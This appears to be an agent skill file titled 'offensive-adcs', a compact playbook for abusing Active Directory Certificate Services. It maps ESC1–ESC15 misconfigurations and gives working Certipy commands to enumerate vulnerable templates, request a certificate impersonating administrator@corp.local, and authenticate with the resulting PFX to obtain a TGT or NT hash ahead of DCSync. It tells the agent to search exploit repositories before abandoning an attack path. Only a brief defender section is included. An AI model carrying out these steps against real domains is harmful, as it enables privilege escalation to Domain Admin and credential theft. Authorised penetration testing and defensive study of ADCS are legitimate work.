---
name: offensive-adcs
description: "Active Directory Certificate Services abuse: Certipy enumeration, ESC1–ESC15 misconfigurations, enrollee-supplied SAN, ESC8 HTTP relay, UnPAC-the-Hash auth with PFX. Use when ADCS/PKI is deployed in the forest. Trigger: ADCS, Certipy, ESC1, ESC8, certificate template, Certified Pre-Owned."
---

# ADCS Abuse (ESC1–ESC15)

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

Misconfigured templates and CA flags turn low priv into Domain Admin via certificates.

## Quick Workflow

1. `certipy find -vulnerable` (or Certify)
2. Map ESC ID → exploit path
3. Request cert / relay to enrollment
4. `certipy auth -pfx` → TGT / NT hash
5. DCSync or lateral with new principal

---

## Enum

```bash
certipy find -u user@corp.local -p pass -dc-ip 10.0.0.1 -vulnerable -stdout
```

### Common ESC map

| ID | Misconfig | Abuse |
|----|-----------|-------|
| ESC1 | Client Auth + ENROLLEE_SUPPLIES_SUBJECT | Cert with arbitrary UPN |
| ESC2 | Any Purpose EKU | Flexible usage |
| ESC3 | Enrollment Agent | On-behalf-of requests |
| ESC4 | Weak template ACL | Rewrite → ESC1 |
| ESC6 | EDITF_ATTRIBUTESUBJECTALTNAME2 | SAN on any template |
| ESC7 | ManageCA | Approve pending |
| ESC8 | HTTP enrollment + no EPA | NTLM relay → DC cert |
| ESC9–10 | Weak cert mapping | UPN spoof mapping |
| ESC11 | RPC enrollment relay | Relay without HTTP |
| ESC13–15 | Policy / altSecID / EKUwu | Group/EKU tricks |

```bash
certipy req -u user@corp.local -p pass -ca CORP-CA -template VulnTemplate   -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
```

ESC8: combine with `offensive-ntlm-relay` + `offensive-ad-coercion`.

---

## Detection / Defender View

- Audit template ACLs & CA flags; require EPA; disable HTTP enrollment if unused
- Alert on unusual certificate requests for privileged UPNs

---

## Engagement Cheatsheet

```text
1) certipy find -vulnerable
2) ESC1 req + auth  OR  ESC8 relay
3) DCSync
```

## Key References

- HackTricks: `windows-hardening/active-directory-methodology/`
- Related: `offensive-active-directory` (index), sibling AD skills
- SpecterOps Certified Pre-Owned; HT: `ad-certificates*`
